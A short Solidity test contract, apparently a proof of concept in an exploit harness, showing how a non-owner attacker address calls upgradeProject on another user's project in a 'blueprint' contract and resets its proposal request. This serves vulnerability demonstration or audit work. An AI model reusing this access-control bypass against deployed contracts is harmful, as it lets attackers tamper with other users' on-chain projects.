// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_153_L00_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC4);
    address constant VICTIM = address(0xB0B);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 pid = _createVictimProject();

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "no active proposal");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "proposal request not reset");
    }

    function _createVictimProject() private returns (bytes32 pid) {
        pid = keccak256("victim-project-1");
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");
    }
}
